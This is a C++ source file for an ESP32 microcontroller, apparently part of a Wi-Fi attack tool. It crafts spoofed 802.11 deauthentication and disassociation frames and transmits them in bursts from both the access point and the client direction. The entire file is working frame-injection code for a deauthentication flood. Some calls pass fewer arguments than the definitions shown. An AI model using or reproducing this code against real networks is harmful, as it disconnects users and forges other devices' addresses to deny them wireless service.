#include "RawTx.h"
#include <esp_wifi.h>
#include <string.h>
#include "../../Log.h"

namespace RawTx {

void fillMgmtFrame(uint8_t *frame, uint8_t subtypeFc, const uint8_t *dest,
                   const uint8_t *src, const uint8_t *bssid, uint8_t reason) {
  frame[0] = subtypeFc;
  frame[1] = 0x00;
  frame[2] = 0x3A;
  frame[3] = 0x01;
  memcpy(frame + 4, dest, 6);
  memcpy(frame + 10, src, 6);
  memcpy(frame + 16, bssid, 6);
  frame[22] = 0xF0;
  frame[23] = 0xFF;
  frame[24] = reason;
  frame[25] = 0x00;
}

esp_err_t wifiRawTx(const uint8_t *frame, size_t len) {
  // parkRadio() must have dropped STA first; en_sys_seq=false fails while
  // associated (ESP_ERR_INVALID_ARG).
  esp_err_t err = esp_wifi_80211_tx(WIFI_IF_STA, frame, len, false);
  if (err == ESP_ERR_INVALID_ARG) {
    err = esp_wifi_80211_tx(WIFI_IF_STA, frame, len, true);
  }
  if (err == ESP_ERR_NO_MEM) {
    vTaskDelay(pdMS_TO_TICKS(1));
    err = esp_wifi_80211_tx(WIFI_IF_STA, frame, len, false);
  }
  return err;
}

int txCopies(const uint8_t *frame, int copies) {
  int ok = 0;
  for (int i = 0; i < copies; i++) {
    esp_err_t err = wifiRawTx(frame);
    if (err != ESP_OK) {
      static uint32_t lastLogMs = 0;
      if (millis() - lastLogMs > 2000) {
        lastLogMs = millis();
        Log::warn("RawTx: TX fail: %s", esp_err_to_name(err));
      }
      break;
    }
    ok++;
    vTaskDelay(pdMS_TO_TICKS(1));
  }
  return ok;
}

uint32_t txBidirectionalBurst(const uint8_t *apBssid, const uint8_t *destMac) {
  uint8_t frame[MGMT_FRAME_LEN];
  uint32_t sent = 0;

  // Direction 1: AP -> STA (dest=client/broadcast, src=AP, bssid=AP)
  fillMgmtFrame(frame, 0xC0, destMac, apBssid, apBssid);
  sent += txCopies(frame, BURST_COPIES);
  fillMgmtFrame(frame, 0xA0, destMac, apBssid, apBssid);
  sent += txCopies(frame, BURST_COPIES);

  // Direction 2: STA -> AP (dest=AP, src=client/broadcast, bssid=AP)
  // Skip when dest is broadcast -- forging src=FF:FF is meaningless.
  bool broadcast = true;
  for (int i = 0; i < 6; i++) {
    if (destMac[i] != 0xFF) {
      broadcast = false;
      break;
    }
  }
  if (!broadcast) {
    fillMgmtFrame(frame, 0xC0, apBssid, destMac, apBssid);
    sent += txCopies(frame, BURST_COPIES);
    fillMgmtFrame(frame, 0xA0, apBssid, destMac, apBssid);
    sent += txCopies(frame, BURST_COPIES);
  }

  return sent;
}

}  // namespace RawTx
